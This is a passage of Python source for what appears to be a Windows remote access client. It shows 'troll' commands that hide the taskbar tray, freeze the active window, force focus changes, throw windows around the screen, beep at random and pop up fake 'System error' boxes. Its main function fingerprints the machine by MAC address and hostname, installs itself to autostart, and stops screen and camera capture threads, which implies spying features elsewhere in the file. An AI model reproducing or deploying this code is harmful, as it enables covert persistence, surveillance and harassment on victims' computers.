            try:
                main = u.FindWindowW("Shell_TrayWnd", None)
                if main:
                    child = u.FindWindowExW(main, 0, "TrayNotifyWnd", None)
                    if child:
                        hwnds.append(child)
            except Exception:
                pass
            if not hwnds:
                return
            for h in hwnds:
                try:
                    u.ShowWindow(h, 0)
                except Exception:
                    pass
            time.sleep(s)
            for h in hwnds:
                try:
                    u.ShowWindow(h, 5)
                except Exception:
                    pass
        threading.Thread(target=f, daemon=True).start()
        return {"ok": True}

    def cmd_troll_freeze(self, args):
        u = self._u32()
        if not u:
            return {"ok": False, "error": "windows_only"}
        s = float(args.get("seconds", 5))

        def f():
            h = u.GetForegroundWindow()
            if not h:
                return
            was_enabled = bool(u.IsWindowEnabled(h))
            try:
                u.SendMessageW(h, 0x000B, 0, 0)
                u.EnableWindow(h, False)
                time.sleep(s)
            finally:
                try:
                    u.SendMessageW(h, 0x000B, 1, 0)
                    u.EnableWindow(h, was_enabled)
                    u.RedrawWindow(h, None, None, 0x0080 | 0x0100 | 0x0001)
                except Exception:
                    pass
        threading.Thread(target=f, daemon=True).start()
        return {"ok": True}

    def cmd_troll_focus(self, args):
        u = self._u32()
        if not u:
            return {"ok": False, "error": "windows_only"}
        import ctypes
        from ctypes import wintypes
        s = float(args.get("seconds", 5))

        def f():
            EnumWindows = u.EnumWindows
            CB = ctypes.WINFUNCTYPE(ctypes.c_bool, wintypes.HWND, wintypes.LPARAM)

            def get_visible():
                windows = []
                def cb(h, l):
                    try:
                        if u.IsWindowVisible(h) and u.GetWindowTextLengthW(h) > 0:
                            windows.append(h)
                    except Exception:
                        pass
                    return True
                EnumWindows(CB(cb), 0)
                return windows

            end = time.time() + s
            idx = 0
            while time.time() < end:
                try:
                    windows = get_visible()
                    if len(windows) < 2:
                        time.sleep(0.3)
                        continue
                    h = windows[idx % len(windows)]
                    u.SetForegroundWindow(h)
                    idx += 1
                except Exception:
                    pass
                time.sleep(0.5)
        threading.Thread(target=f, daemon=True).start()
        return {"ok": True}

    def cmd_troll_disco(self, args):
        u = self._u32()
        if not u:
            return {"ok": False, "error": "windows_only"}
        import ctypes
        import random
        from ctypes import wintypes
        s = float(args.get("seconds", 5))

        def f():
            Enum = u.EnumWindows
            CB = ctypes.WINFUNCTYPE(ctypes.c_bool, wintypes.HWND, wintypes.LPARAM)

            def cb(hwnd, l):
                try:
                    if u.IsWindowVisible(hwnd):
                        u.MoveWindow(hwnd, random.randint(0, 800),
                                     random.randint(0, 500), 400, 300, True)
                except Exception:
                    pass
                return True
            end = time.time() + s
            while time.time() < end:
                try:
                    Enum(CB(cb), 0)
                except Exception:
                    pass
                time.sleep(0.4)
        threading.Thread(target=f, daemon=True).start()
        return {"ok": True}

    def cmd_troll_almost(self, args):
        if not IS_WINDOWS:
            return {"ok": False, "error": "windows_only"}
        try:
            import winsound
        except Exception:
            return {"ok": False, "error": "winsound_missing"}
        import random
        s = float(args.get("seconds", 5))

        def f():
            end = time.time() + s
            while time.time() < end:
                if random.random() < 0.2:
                    try:
                        winsound.Beep(800, 100)
                    except Exception:
                        pass
                time.sleep(2)
        threading.Thread(target=f, daemon=True).start()
        return {"ok": True}

    def cmd_troll_notify(self, args):
        u = self._u32()
        if not u:
            return {"ok": False, "error": "windows_only"}
        s = float(args.get("seconds", 5))

        def f():
            end = time.time() + s
            count = 0
            while time.time() < end and count < 4:
                try:
                    threading.Thread(
                        target=lambda: u.MessageBoxW(
                            0, "System error", "Windows", 0x10 | 0x1000),
                        daemon=True,
                    ).start()
                except Exception:
                    pass
                count += 1
                time.sleep(1.5)
        threading.Thread(target=f, daemon=True).start()
        return {"ok": True}


def main():
    cfg = _loadcfg()
    if not cfg.get("client_id"):
        import uuid as _uuid, hashlib as _hashlib
        mac = _uuid.getnode()
        raw = f"{mac}-{socket.gethostname()}".encode()
        cfg["client_id"] = _hashlib.sha256(raw).hexdigest()[:16]
        _savecfg(cfg)
    log(f"server={SERVER} mode={cfg.get('mode') or detect_mode()} id={cfg['client_id']}")
    if IS_WINDOWS and IS_FROZEN:
        add_to_autostart()
    c = RemoteClient(cfg)
    try:
        c.run()
    except KeyboardInterrupt:
        log("bye")
    finally:
        c._stop = True
        c.stop_screen()
        c.stop_camera()


if __name__ == "__main__":
    main()
